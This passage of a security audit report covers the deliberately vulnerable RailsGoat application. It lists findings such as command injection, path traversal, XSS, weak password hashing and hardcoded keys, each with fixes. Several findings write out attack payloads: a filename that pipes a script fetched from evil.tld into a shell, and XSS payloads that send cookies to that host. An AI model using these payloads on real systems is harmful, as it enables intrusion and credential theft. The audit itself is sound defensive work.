- **Explanation**: The strong-parameters whitelist explicitly includes the privileged `admin` column, so any client can submit `user[admin]=1` and be promoted to administrator (the misleading comment does not restrict the whitelist). Combined with the IDOR on line 29 this also lets a low-privileged user escalate *other* accounts, or themselves, to full admin. Authorization-relevant flags must never be mass-assignable.

## app/controllers/work_info_controller.rb

### [MEDIUM] Broken Access Control / IDOR on Work Info Lookup
- **File**: `app/controllers/work_info_controller.rb:3`
- **CWE**: CWE-862 (Missing Authorization) — with element of CWE-639 (Authorization Bypass Through User-Controlled Key)
- **Evidence**:
```
  def index
    @user = User.find_by(id: params[:user_id])
    if !(@user) || @user.admin
      flash[:error] = "Sorry, no user with that user id exists"
      redirect_to home_dashboard_index_path
    end
  end
```
- **Explanation**: The action takes the target user identifier directly from the request (`params[:user_id]`) and loads that record with no authentication requirement and no check that the requesting principal is the owner of, or otherwise entitled to, that user's data. The only conditions evaluated are "user exists" and "user is not an admin" — neither of which constrains *who* is asking. An attacker (any anonymous visitor if `ApplicationController` has no global `before_action :authenticate`, or any low-privileged logged-in user otherwise) can enumerate sequential `user_id` values and retrieve the `index` view rendered with `@user`, disclosing other users' employment/work information. This is a classic insecure direct object reference: the object key is fully attacker-controllable and unbound to the session identity. The fix is to require authentication for the action and authorize against the session identity, e.g. derive the user from `current_user` instead of the parameter, or add `authorize! :read, @user` / a `before_action :authenticate_user!` plus an ownership/admin check, and use `redirect_to ... and return` (or `return redirect_to ...`) so the unauthenticated path never renders data.

Note: the missing `return` after the `redirect_to` calls is a correctness bug (it produces an `AbstractController::DoubleRenderError` rather than the intended redirect) but is not itself exploitable; the authorization gap above is the substantive issue.

## app/models/benefits.rb

### [CRITICAL] OS Command Injection via uploaded filename in `system` call
- **File**: `app/models/benefits.rb:15`
- **CWE**: CWE-78
- **Evidence**:
```
        silence_streams(STDERR) { system("cp #{full_file_name} #{data_path}/bak#{Time.zone.now.to_i}_#{file.original_filename}") }
```
- **Explanation**: `system` is called with a single interpolated string, so Ruby hands it to the shell (`sh -c`). `full_file_name` is built directly from `file.original_filename`, which is attacker-controlled (the `filename` field of the multipart `Content-Disposition` header). A filename such as `x.pdf; curl http://evil.tld/s.sh|sh;` or `` `id` `` is executed with the privileges of the Rails process, giving full remote code execution (data exfiltration, DB credential theft from `config/database.yml`, persistence, lateral movement). The redirection of STDERR only hides errors, not the injection itself. Fix: use the array form (`system("cp", src, dst)`) and sanitize/derive a safe basename.

### [CRITICAL] Path traversal / arbitrary file write via unsanitized `original_filename`
- **File**: `app/models/benefits.rb:6`
- **CWE**: CWE-22
- **Evidence**:
```
    def self.save(file, backup = false)
      data_path = Rails.root.join("public", "data")
      full_file_name = "#{data_path}/#{file.original_filename}"
      f = File.open(full_file_name, "wb+")
      f.write file.read
      f.close
```
- **Explanation**: The destination path is concatenated with the client-supplied `file.original_filename` without any sanitization (`File.basename` / whitelist of characters). An attacker can supply a filename such as `../../../../app/controllers/application_controller.rb`, `../../../config/master.key`, or `../../../config/database.yml` to overwrite arbitrary files writable by the application user (source code, secrets, initializers), leading to remote code execution or credential disclosure. Even without `..`, the file is written into `public/data`, so any uploaded content (e.g. HTML/SVG) is served statically from the app origin, enabling stored XSS / same-origin script execution. Fix: reject path separators, use `File.basename`, restrict extensions/MIME types, and store outside the public document root.

## app/models/user.rb

### [HIGH] Passwords hashed with unsalted MD5
- **File**: `app/models/user.rb:45`
- **File**: `app/models/user.rb:55`
- **CWE**: CWE-327 (also CWE-916 – Password Hash With Insufficient Computational Effort)
- **Evidence**:
```
    def hash_password
      if will_save_change_to_password?
        self.password = Digest::MD5.hexdigest(self.password)
      end
    end
```
```
      if user.password == Digest::MD5.hexdigest(password)
```
- **Explanation**: Passwords are stored as a single, un salted MD5 digest computed with a fast general-purpose hash. Any attacker who obtains the user table (SQL injection, backup leak, read-only DB credential) can recover passwords instantly with rainbow tables or GPU brute force — no per-password salt means identical passwords across accounts collapse to one lookup, and no key-stretching (bcrypt/argon2/PBKDF2) means billions of guesses per second. The 6–40 character limit and weak format further reduce the search space. Additionally, the comparison `user.password == ...` is not constant-time. Replace with `has_secure_password`/`bcrypt` (`Digest::MD5` must never be used for password storage).

### [HIGH] Authentication token derived deterministically from the user's primary key
- **File**: `app/models/user.rb:61`
- **CWE**: CWE-330 (Use of Insufficiently Random Values) / CWE-336 (Shared Secret in Nonce/Deterministic Construction)
- **Evidence**:
```
    def generate_token(column)
      loop do
        self[column] = Encryption.encrypt_sensitive_value(self.id)
        break unless User.exists?(column => self[column])
      end
```
- **Explanation**: The `auth_token` is the only entropy-free function of the record: `Encryption.encrypt_sensitive_value(self.id)` encrypts a small, sequential integer. This means (a) the token has no random component supplied by `SecureRandom`, so its whole security rests on the confidentiality of the encryption key/scheme; if the scheme is deterministic (ECB, fixed IV, or a reversible encoding such as a reversible cipher/base conversion) an attacker who sees a handful of `(id, token)` pairs — or who can brute-force the 32-bit id space — can compute the token for any other user and hijack sessions/API access; (b) the token never rotates (it is only generated `after_create`), so a leaked token is valid forever with no revocation path; (c) since ids are sequential, tokens for all other accounts can be predicted once one is known. Use `SecureRandom.urlsafe_base64(32)` (or a random token with a stored digest) and rotate it on demand.

### [MEDIUM] User enumeration through distinct authentication error messages
- **File**: `app/models/user.rb:44`
- **CWE**: CWE-204 (Observable Response Discrepancy) / CWE-203
- **Evidence**:
```
      user = find_by_email(email)
      raise "#{email} doesn't exist!" if !(user)
      if user.password == Digest::MD5.hexdigest(password)
        auth = user
      else
        raise "Incorrect Password!"
      end
```
- **Explanation**: The login flow returns a different error string depending on whether the account exists, letting an attacker enumerate valid email addresses simply by submitting candidates (no credentials required). Combined with the un salted MD5 hashes this is a full account-targeting toolkit, and the enumerated e-mail is also echoed verbatim into the raised message, so the message commonly ends up rendered in error pages or logs — turning the enumeration into reflected content/log injection (CRLF/log forging) if the exception text is surfaced. A single generic "Invalid email or password" failure (with equal timing/work factor) removes the oracle.

### [MEDIUM] Password strength/presence validation is bypassable (blank or weak passwords accepted)
- **File**: `app/models/user.rb:5`
- **CWE**: CWE-521 (Weak Password Requirements)
- **Evidence**:
```
   validates :password, presence: true,
                        confirmation: true,
                        length: {within: 6..40},
                        on: :create,
                        if: :password
```
- **Explanation**: The `if: :password` guard means that when `password` is `nil` or `""` the `presence` validator is skipped entirely, so a `User` record can be created with no password at all (and the record then stores `Digest::MD5.hexdigest("")`, i.e. the well-known constant `d41d8cd98f00b204e9800998ecf8427e`, which authenticates against any later attempt sending an empty password). Because the validators are scoped `on: :create`, no length/confirmation policy is enforced on updates, so an existing account's password can be changed to a single character through any update path that reaches `save(validate: false)`-free update paths — making trivially guessable credentials persistent. Remove the `if:` guard and validate presence/length on every save where a password is assigned.

## app/models/work_info.rb

### [HIGH] SSN encryption callback disabled — PII stored in cleartext
- **File**: `app/models/work_info.rb:5`
- **CWE**: CWE-312
- **Evidence**:
```ruby
  #before_save :encrypt_ssn
```
- **Explanation**: The only code path that ever populates `encrypted_ssn` and wipes the `SSN` column is `encrypt_ssn`, and it is disabled by the commented-out `before_save`. As a result every record is persisted with the raw Social Security number in the `SSN` column (and correspondingly `encrypted_ssn` is never set, so `decrypt_ssn`/`last_four` blow up on `nil`). Any attacker who obtains a database dump, a read-only DB credential, a backup, or who triggers an error/`to_json`-style serialization that includes model attributes gains full plaintext SSNs — a directly reportable PCI/GLBA/identity-theft exposure. Note also that even when the callback is re-enabled, the plaintext is only removed on the model instance, so the value still transits logs, `params`, and `attribute_before_last_save` style introspection.

### [HIGH] Unauthenticated AES-256-CBC used for SSN confidentiality/integrity
- **File**: `app/models/work_info.rb:39`
- **CWE**: CWE-353
- **Evidence**:
```ruby
  def cipher_type
    "aes-256-cbc"
  end
```
- **Explanation**: The scheme is bare CBC with no HMAC (no encrypt-then-MAC) and no AEAD mode, so ciphertexts are unauthenticated and bit-flippable. `decrypt_ssn` feeds stored bytes straight into `aes.decrypt`, and `last_four` reflects part of the decrypted plaintext; an attacker who can influence `encrypted_ssn` (mass-assignment on the model, an import/admin field, a compromised upstream record) can perform classic padding-oracle / bit-flipping attacks: crafted ciphertexts produce distinguishable `OpenSSL::Cipher::CipherError` vs. successful-decryption responses, letting him decrypt or forge SSN records byte-by-byte without the key. CBC also leaks plaintext equality/prefixes across records. The fix is an AEAD construction (`aes-256-gcm`) or encrypt-then-MAC with a separate HMAC key.

### [MEDIUM] Raw application secret used directly as AES key (no KDF, truncated material)
- **File**: `app/models/work_info.rb:15`
- **CWE**: CWE-321
- **Evidence**:
```ruby
    aes.key = key[0..31]
```
- **Explanation**: The per-record "key" is nothing more than the first 32 characters of a single global constant `KEY` shared by every user; there is no key derivation (HKDF/PBKDF2), no per-user key separation, and only a per-user IV. Consequently a single leaked `KEY` value compromises all SSNs in the table, and because the key material is a raw secret rather than a KDF output, whatever entropy the operator chose for `KEY` is reduced to the first 32 characters (e.g. if `KEY` is a hex string the effective key space is only the first 32 hex digits, 128 bits, and rotation of the tail of the string has no effect). This also makes `key[0..31]` silently truncate instead of failing when a shorter secret is configured, so operators can unknowingly run with a weak key. Derive per-record keys with a KDF and use `OpenSSL::Cipher#key_len` to validate the length.

### [LOW] Missing integrity check when key material is absent/mismatched (fail-open lookup)
- **File**: `app/models/work_info.rb:35`
- **CWE**: CWE-754
- **Evidence**:
```ruby
  def iv
    raise "No IV for this User" unless self.key_management.try(:iv).present?
    self.key_management.iv
  end
```
- **Explanation**: The IV is bound to the record only through the `key_management` association, which is `dependent: :destroy` (line 4). If that row is deleted and later re-created (or a new row is attached to the same `user_id`), the ciphertext in `work_info` is still decrypted with whatever IV the new row carries, producing garbage plaintext that is silently returned by `decrypt_ssn`/`last_four` rather than being rejected — an integrity failure the application cannot detect, and a precondition that makes IV-reuse across records possible if the association is re-seeded with a previously used value. There is no stored IV/authentication tag alongside the ciphertext to detect this.

## app/views/layouts/shared/_header.html.erb

### [HIGH] Stored XSS via `html_safe` on user-controlled first name
- **File**: `app/views/layouts/shared/_header.html.erb:47`
- **CWE**: CWE-79
- **Evidence**:
```
                  <span class="text-dark"><%= current_user.first_name.html_safe %></span>
```
- **Explanation**: `first_name` is attacker-controlled data (it comes from the user's own registration/profile update, and in many apps from admin-supplied or imported records). Calling `html_safe` on it marks the string as trusted, so ERB's auto-escaping is disabled and the raw value is written into the page. A user registers with a first name such as `<img src=x onerror=fetch('//evil.tld/'+document.cookie)>` or `<script>...</script>`, and the payload is rendered unescaped in the global header on every authenticated page. Because the header is rendered inside the authenticated layout, the injected script runs with the victim's session context: it can read/steal cookies and the CSRF `authenticity_token`, perform same-origin state-changing requests (password change, account/email change, admin actions if an admin/other user views the payload), redirect the browser, or deface/phish the page. The `<!-- VULNERABILITY ... -->` comment even documents the wrong assumption that marking a string "safe" prevents problems; the fix is to remove `.html_safe` (or use `strip_tags`/allow-list sanitization) and rely on Rails' default HTML escaping.

## app/views/sessions/new.html.erb

### [HIGH] DOM-based Cross-Site Scripting (XSS) via URL hash written to DOM with `document.write`
- **File**: `app/views/sessions/new.html.erb:81`
- **CWE**: CWE-79
- **Evidence**:
```erb
  <!-- VULNERABILITY: XSS via URL hash parameter -->
  <script>
    // support for multiple languages coming soon!
    try {
      var hashParam = location.hash.split("#")[1];
      if (hashParam) {
        var paramName = hashParam.split('=')[0];
        var paramValue = decodeURIComponent(hashParam.split('=')[1]);
        // VULNERABLE: Directly writing user input to DOM
        document.write("<div class='alert alert-info mt-3'>" + paramValue + "</div>");
      }
    } catch(err) {
      // Silently fail
    }
  </script>
```
- **Explanation**: The page reads the URL fragment (`location.hash`, which is fully attacker-controlled and never sent to the server), strips the leading `#`, decodes it with `decodeURIComponent`, and injects the result directly into the document via `document.write` inside an HTML string — with no sanitization, encoding, or `textContent` assignment. Because the value is parsed as HTML, an attacker can inject arbitrary markup and script. A victim only needs to click a crafted link on the login page, e.g.:

  `https://target/sessions/login#x=<img src=x onerror=fetch('//evil.tld/?c='+document.cookie)>`

  or `<svg/onload=...>` / `<script src=//evil.tld/x.js></script>` (the latter via injected element rather than inline script, which `document.write` would also execute in this position). Since this is the authentication form, the injected script can:
  - steal or forge the contents of the `email` / `password` fields and exfiltrate them as the user types (credential theft),
  - rewrite the form `action` or the hidden `url` field to submit harvested credentials to an attacker-controlled host,
  - perform same-origin requests (CSRF against any authenticated/admin session on the same origin), deface the page, or drive further phishing.

  The `try/catch` only masks parsing errors; it does not mitigate the injection. Fix by rendering the message with `document.createElement` + `textContent` (or omitting it entirely), and validating the parameter against an allow-list.

## config/initializers/constants.rb

### [CRITICAL] Hardcoded Cryptographic Salt in Source Code
- **File**: `config/initializers/constants.rb:2`
- **CWE**: CWE-798
- **Evidence**:
```
ACCESS_TOKEN_SALT = "S4828341189aefiasd#ASDF"
```
- **Explanation**: The salt used to derive/protect access tokens is committed in plaintext in the repository. Anyone with read access to the source (developers, CI logs, a leaked repo, a source-disclosure or path-traversal bug, or a compromised mirror) obtains the exact value. With the salt known, an attacker can precompute rainbow tables / brute-force the token input space offline and forge or recover valid access tokens for any user, fully bypassing authentication. Because it is a compile-time constant, it also cannot be rotated without a code release, so the compromise is permanent until every deployment is patched. The secret must be loaded from an environment variable or a secrets manager and per-environment unique.

### [HIGH] Static, Hardcoded Initialization Vector for Encryption
- **File**: `config/initializers/constants.rb:4`
- **CWE**: CWE-329
- **Evidence**:
```
RG_IV = "PPKLKAJDKGHALDJL482823458028"
```
- **Explanation**: The initialization vector is a fixed literal reused for every encryption operation (and is also published in the repository). A constant IV destroys the semantic security of CBC/CTR-style modes: identical plaintexts produce identical ciphertexts, letting an attacker detect duplicate records/values, perform replay and ciphertext-swapping/plaintext-tampering attacks, and build statistical dictionaries of sensitive values. It also confirms the accompanying key material is likely equally static, making all encrypted data effectively decryptable by anyone with repo access. Each encryption must use a fresh, random, unique IV (or AES-GCM with a random nonce) generated at runtime and stored/transmitted with the ciphertext.

### [MEDIUM] Low-Entropy, Guessable Constant Secrets
- **File**: `config/initializers/constants.rb:2`
- **CWE**: CWE-326
- **Evidence**:
```
ACCESS_TOKEN_SALT = "S4828341189aefiasd#ASDF"

RG_IV = "PPKLKAJDKGHALDJL482823458028"
```
- **Explanation**: Both constants are short, human-typed strings with predictable structure (letters + a digit run) rather than high-entropy random bytes. Even ignoring the source disclosure, they are within reach of dictionary/mask attacks: the value can be recovered from a hash or ciphertext by an attacker who obtains it once, or guessed if it derives from a known team/password pattern. Cryptographic salts and IVs should be at least 128 bits of CSPRNG output (e.g. `SecureRandom.hex(16)`), not hand-written literals.

## config/initializers/key.rb

### [HIGH] Hard-coded Cryptographic Key in Source Code
- **File**: `config/initializers/key.rb:16`
- **CWE**: CWE-321 (Use of Hard-coded Cryptographic Key)
- **Evidence**:
```
if Rails.env.production?
  # Specify env variable/location/etc. to retrieve key from
else
  KEY = "123456789101112123456789101112123456789101112"
end
```
- **Explanation**: The application's cryptographic key is embedded as a plain-text constant directly in the source tree (and therefore in version control, backups, and any build artifact). Anyone with read access to the repository — or anyone who obtains the deployed bundle — recovers the key and can forge/decrypt anything it protects (e.g. signed tokens, encrypted payloads, session/material integrity checks), completely defeating the protection the key provides. Because the value is a short, low-entropy, trivially guessable ASCII sequence ("123456789101112…" repeated), an attacker who does not even have source access can brute-force or guess it. Additionally, the `production?` branch is empty and never assigns `KEY`, so there is no real secret-rotation/external-secret mechanism: any environment that ends up evaluating the `else` branch (misconfigured `RAILS_ENV`, console/asset-precompile tasks, staging built from production code, `Rails.env` defaults) ships the same static key into a deployed system. The correct pattern is to load the key from an environment variable or a secrets manager/encrypted credentials (`Rails.application.credentials`), and to rotate any key that has been committed.

## config/initializers/session_store.rb

### [MEDIUM] Sensitive Session Cookie Without 'HttpOnly' Flag
- **File**: `config/initializers/session_store.rb:4`
- **CWE**: CWE-1004
- **Evidence**:
```
   4  Railsgoat::Application.config.session_store :cookie_store, key: "_railsgoat_session", httponly: false
```
- **Explanation**: The application explicitly disables the `HttpOnly` attribute on the session cookie `_railsgoat_session`. Because the cookie is readable from JavaScript (`document.cookie`), any XSS flaw anywhere in the app — or any injected third-party script (compromised CDN asset, browser extension, DOM XSS sink) — can exfiltrate the session identifier to an attacker-controlled server. The attacker then replays the cookie to hijack the victim's authenticated session, bypassing the login/2FA flow entirely. The session cookie should always be issued with `httponly: true` (the framework default) so server-side code alone owns it.

### [MEDIUM] Session Cookie Issued Without 'Secure' Attribute
- **File**: `config/initializers/session_store.rb:4`
- **CWE**: CWE-614
- **Evidence**:
```
   4  Railsgoat::Application.config.session_store :cookie_store, key: "_railsgoat_session", httponly: false
```
- **Explanation**: No `secure: true` (and no `force_ssl`) is configured, so `_railsgoat_session` is sent over unencrypted `http://` connections as well as `https://`. An attacker on the network path (malicious Wi‑Fi, ARP spoofing, SSL‑strip downgrade of a hardcoded `http://` link) can passively capture the session cookie or inject a request that causes the browser to transmit it in clear text, leading to full session hijacking. The cookie should be marked `secure: true` and the app should redirect HTTP to HTTPS.

## openshift-configs/Dockerfile

### [HIGH] Outdated, End-of-Life Ruby Base Image with Known CVEs
- **File**: `openshift-configs/Dockerfile:1`
- **CWE**: CWE-1104 (Use of Unmaintained Third Party Components)
- **Evidence**:
```
FROM ruby:2.6.5
RUN apt-get update -qq && apt-get install -y build-essential libpq-dev nodejs
```
- **Explanation**: The image is pinned to Ruby 2.6.5 (released Dec 2019), which is long past end-of-life and carries numerous published CVEs — e.g. the `REXML` XXE / DoS issues (CVE-2021-41817), URI::ws path/credential handling flaws (CVE-2021-41819), `WEBrick` request-smuggling / DoS (CVE-2020-25613, CVE-2021-41816), `Net::IMAP`/`resolv`/`CGI` DoS and injection issues (CVE-2021-31810, CVE-2021-32094, CVE-2021-31799-series fixes missing), and the underlying Debian buster apt packages are frozen and unpatched. Because the Dockerfile never refreshes or rebases the base layer, every deployment inherits these known-vulnerable interpreters and system libraries, giving an attacker a permanent, publicly documented attack surface (RCE primitives, SSRF/credential leakage in URI parsing, request smuggling against the app server, DoS). The build must move to a maintained tag (e.g. a current `ruby:x.y-slim`) and be re-pinned regularly.

### [LOW] Unfiltered Build Context Copied Into Image Layers (Secret/Source Exposure)
- **File**: `openshift-configs/Dockerfile:8`
- **CWE**: CWE-200 (Exposure of Sensitive Information to an Unauthorized Actor)
- **Evidence**:
```
ADD . /myapp
```
- **Explanation**: `ADD . /myapp` copies the entire build context into the image with no `.dockerignore` filtering and no allow-list. Any file present in the repository directory — `.env` / `database.yml` with credentials, `config/master.key`, private keys, `.git` history, local dumps — becomes a permanent layer in the image. Because container images are pushed to and pullable from the OpenShift internal registry by anyone with read access to the project (and layers survive `RUN` commands that delete files), such secrets can be recovered by anyone who can pull the image. Copy only the required application paths (or add a `.dockerignore`) to prevent credential leakage.
